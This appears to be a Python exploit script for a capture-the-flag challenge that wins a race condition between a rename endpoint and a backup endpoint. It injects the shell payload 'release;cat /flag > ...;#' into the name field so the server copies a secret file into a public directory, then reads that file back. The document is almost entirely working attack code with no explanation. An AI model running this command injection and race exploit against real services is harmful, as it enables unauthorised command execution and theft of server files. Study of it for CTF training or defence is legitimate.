import argparse
import threading
import time

import requests


def rename(session, base_url, name):
    res = session.post(
        f"{base_url}/rename",
        data={"name": name},
        timeout=3,
    )
    res.raise_for_status()


def backup(session, base_url):
    try:
        session.post(f"{base_url}/backup", timeout=3)
    except requests.RequestException:
        pass


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("url", help="Challenge URL, for example http://127.0.0.1:36370")
    parser.add_argument("--tries", type=int, default=80)
    parser.add_argument("--output", default="loot.txt")
    args = parser.parse_args()

    base_url = args.url.rstrip("/")
    session = requests.Session()
    payload = f"release;cat /flag > /srv/app/public/{args.output};#"

    for i in range(args.tries):
        rename(session, base_url, "release")

        t = threading.Thread(target=backup, args=(session, base_url))
        t.start()
        time.sleep(0.04)
        rename(session, base_url, payload)
        t.join()

        res = session.get(f"{base_url}/public/{args.output}", timeout=3)
        if res.status_code == 200 and res.text.strip():
            print(res.text.strip())
            return

        print(f"try {i + 1}: race missed")

    raise SystemExit("exploit failed")


if __name__ == "__main__":
    main()
